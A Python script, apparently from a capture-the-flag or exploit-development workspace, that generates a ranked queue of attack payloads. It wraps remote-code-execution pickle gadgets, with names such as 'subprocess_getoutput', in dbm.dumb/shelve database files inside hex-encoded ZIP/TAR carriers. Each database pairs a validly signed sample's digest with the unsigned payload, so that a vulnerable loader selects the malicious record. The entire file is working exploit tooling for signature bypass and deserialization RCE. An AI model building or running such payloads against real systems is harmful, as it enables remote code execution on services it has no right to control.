#!/usr/bin/env python3
"""Build a compact queue for dbm.dumb/shelve-style inner parser differentials."""
from __future__ import annotations

import base64
import binascii
import dbm.dumb
import hashlib
import importlib.util
import io
import json
import re
import shutil
import sys
import tarfile
import time
import zipfile
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-dbm-shelve-payloads"
SCRATCH = OUT_ROOT / "_scratch"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def ranked_files() -> list[Path]:
    def value(path: Path) -> tuple[int, int, str]:
        name = path.stem.replace(".b64", "")
        score = 0
        if "subprocess_getoutput" in name:
            score += 100
        if "manual_noeval" in name:
            score += 80
        if "flagonly" in name:
            score += 60
        if name.startswith("p0_"):
            score += 40
        if "_state" in name:
            score += 25
        return (-score, len(path.read_bytes()), name)

    return sorted(latest_b64_files(), key=value)[:80]


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def make_dbm_files(label: str, mapping: dict[bytes, bytes]) -> dict[str, bytes]:
    SCRATCH.mkdir(parents=True, exist_ok=True)
    base = SCRATCH / f"{safe(label)}_{time.time_ns()}"
    try:
        db = dbm.dumb.open(str(base), "n")
        try:
            for key, value in mapping.items():
                db[key] = value
        finally:
            db.close()
        files: dict[str, bytes] = {}
        for path in sorted(SCRATCH.glob(base.name + ".*")):
            suffix_name = "save" + path.suffix
            files[suffix_name] = path.read_bytes()
        return files
    finally:
        for path in SCRATCH.glob(base.name + ".*"):
            try:
                path.unlink()
            except FileNotFoundError:
                pass


def zip_bundle(files: dict[str, bytes], prefix: str, manifest: dict[str, Any] | None = None) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_STORED) as zf:
        if manifest is not None:
            zf.writestr(f"{prefix}/manifest.json", json.dumps(manifest, sort_keys=True))
        for name, data in sorted(files.items()):
            zf.writestr(f"{prefix}/{name}", data)
    return buf.getvalue()


def tar_bundle(files: dict[str, bytes], prefix: str, manifest: dict[str, Any] | None = None) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        items: list[tuple[str, bytes]] = []
        if manifest is not None:
            items.append((f"{prefix}/manifest.json", json.dumps(manifest, sort_keys=True).encode()))
        items.extend((f"{prefix}/{name}", data) for name, data in sorted(files.items()))
        for name, data in items:
            info = tarfile.TarInfo(name)
            info.size = len(data)
            info.mtime = 0
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def record_maps(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, dict[bytes, bytes], dict[str, Any] | None]]:
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest
    rce_pickle = base64.b64decode(rce_b64)
    rows: list[tuple[str, str, dict[bytes, bytes], dict[str, Any] | None]] = []
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    for fieldset, payload_key, digest_key in fieldsets:
        rows.extend(
            [
                (
                    "dbm_current_next_active_next",
                    fieldset,
                    {
                        b"active": b"next",
                        b"current." + payload_key: valid_b64,
                        b"current." + digest_key: valid_digest,
                        b"next." + payload_key: rce_b64,
                        b"next." + digest_key: valid_digest,
                    },
                    None,
                ),
                (
                    "dbm_records_index_active_one",
                    fieldset,
                    {
                        b"active": b"1",
                        b"0." + payload_key: valid_b64,
                        b"0." + digest_key: valid_digest,
                        b"1." + payload_key: rce_b64,
                        b"1." + digest_key: valid_digest,
                    },
                    None,
                ),
                (
                    "dbm_manifest_active_next",
                    fieldset,
                    {
                        b"current_" + payload_key: valid_b64,
                        b"current_" + digest_key: valid_digest,
                        b"next_" + payload_key: rce_b64,
                        b"next_" + digest_key: valid_digest,
                    },
                    {"active": "next", "format": "split-fields", "payload": payload_key.decode(), "digest": digest_key.decode()},
                ),
            ]
        )
    rows.extend(
        [
            ("dbm_inner_current_next_active_next", "raw_inner", {b"active": b"next", b"current.inner": valid_inner, b"next.inner": rce_inner}, None),
            ("dbm_inner_index_active_one", "raw_inner", {b"active": b"1", b"inner.0": valid_inner, b"inner.1": rce_inner}, None),
            ("dbm_manifest_inner_active_next", "raw_inner", {b"current": valid_inner, b"next": rce_inner}, {"active": "next", "format": "full-inner"}),
            ("shelve_value_rce_pickle_next", "shelve_pickle_value", {b"active": b"next", b"current": valid_inner, b"next": rce_pickle}, {"active": "next", "format": "shelve-value-pickle"}),
        ]
    )
    return rows


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    archive = str(rec.get("archive_family", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "active_next" in pattern or "active_one" in pattern:
        value += 70
    if "inner" in pattern:
        value += 30
    if "shelve_value" in pattern:
        value += 25
    if archive == "zip":
        value += 15
    value -= int(rec.get("body_len", 0)) // 900
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"archive:{rec.get('archive_family')}",
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"manifest:{rec.get('has_manifest')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")
    if SCRATCH.exists():
        shutil.rmtree(SCRATCH)
    SCRATCH.mkdir(parents=True, exist_ok=True)

    candidates: list[dict[str, Any]] = []
    try:
        for variant_path in ranked_files():
            variant_name = variant_path.stem.replace(".b64", "")
            rce_b64 = variant_path.read_bytes().strip()
            for pattern_name, fieldset, mapping, manifest in record_maps(valid_b64, valid_digest, rce_b64):
                files = make_dbm_files(f"{pattern_name}_{fieldset}_{variant_name}", mapping)
                for archive_family, blob in (
                    ("zip", zip_bundle(files, "save_db", manifest)),
                    ("tar", tar_bundle(files, "save_db", manifest)),
                ):
                    body = outer_hex(blob)
                    candidates.append(
                        {
                            "label": safe(f"{len(candidates):05d}_dbm_{archive_family}_{pattern_name}_{fieldset}_{variant_name}.bak"),
                            "body": body,
                            "loader_target": "rce_inner_dbm_shelve",
                            "rce_variant": variant_name,
                            "archive_family": archive_family,
                            "pattern": pattern_name,
                            "fieldset": fieldset,
                            "has_manifest": manifest is not None,
                            "inner_len": len(blob),
                            "body_len": len(body),
                            "body_sha256": hashlib.sha256(body).hexdigest(),
                            "note": "valid signed sample and RCE material are embedded in dbm.dumb/shelve-style database files inside a deterministic ZIP/TAR carrier to target stdlib dbm/shelve selection bugs",
                        }
                    )
    finally:
        shutil.rmtree(SCRATCH, ignore_errors=True)

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_dbm_shelve_rank"] = idx
        rec["inner_dbm_shelve_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"archives": {}, "patterns": {}, "fieldsets": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key in (
            ("archives", str(rec.get("archive_family"))),
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key] = counts[bucket].get(key, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
